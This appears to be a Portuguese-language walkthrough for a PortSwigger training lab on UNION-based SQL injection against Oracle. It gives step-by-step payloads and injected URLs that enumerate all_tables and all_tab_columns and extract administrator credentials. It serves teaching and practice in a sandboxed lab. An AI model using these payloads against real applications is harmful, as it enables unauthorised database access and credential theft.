# Lab 10 — SQL injection attack, listing the database contents on Oracle

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle
**Categoria:** SQL Injection

## Objetivo
Listar o conteúdo do banco Oracle para encontrar a tabela de usuários com nome aleatório, descobrir as colunas e fazer login como `administrator`.

## Vulnerabilidade
O parâmetro `category` é vulnerável a SQL injection em um banco Oracle. Em vez de `information_schema`, o Oracle usa `all_tables` e `all_tab_columns` para metadados. Em Oracle, todo SELECT precisa de `FROM`. Nomes de tabelas no Oracle são em maiúsculas.

## Passos para resolver
1. Confirmar número de colunas com Oracle syntax (são 2 de texto):
   ```sql
   ' UNION SELECT NULL,NULL FROM dual--
   ```

2. Listar todas as tabelas do Oracle:
   ```sql
   ' UNION SELECT table_name,NULL FROM all_tables--
   ```
   URL: `/filter?category=Gifts'+UNION+SELECT+table_name,NULL+FROM+all_tables--`
   Procure uma tabela com nome parecido com `USERS_ABCDEF` (Oracle usa maiúsculas).

3. Listar colunas da tabela encontrada:
   ```sql
   ' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_ABCDEF'--
   ```
   URL: `/filter?category=Gifts'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_ABCDEF'--`

4. Extrair credenciais:
   ```sql
   ' UNION SELECT USERNAME_XXX,PASSWORD_XXX FROM USERS_ABCDEF--
   ```

5. Fazer login com as credenciais do `administrator` em `/login`.

## Payload
Etapa 2 — listar tabelas:
```sql
' UNION SELECT table_name,NULL FROM all_tables--
```

Etapa 3 — listar colunas:
```sql
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_ABCDEF'--
```

Etapa 4 — extrair credenciais:
```sql
' UNION SELECT USERNAME_XXX,PASSWORD_XXX FROM USERS_ABCDEF--
```

Comparação Oracle vs non-Oracle:
| Ação | non-Oracle | Oracle |
|---|---|---|
| Listar tabelas | `information_schema.tables` | `all_tables` |
| Listar colunas | `information_schema.columns` | `all_tab_columns` |
| FROM em SELECT simples | Não necessário | Obrigatório (use `dual`) |
| Case sensitivity | Minúsculas | MAIÚSCULAS |

## Por que funciona
- Oracle não implementa o `information_schema` padrão SQL.
- `all_tables` retorna todas as tabelas acessíveis ao usuário atual no Oracle.
- `all_tab_columns` é equivalente ao `information_schema.columns` para Oracle.
- A diferença de case (maiúsculas no Oracle) pode causar falhas se o nome da tabela for passado em minúsculas — é crucial usar MAIÚSCULAS ao filtrar por `table_name` no Oracle.
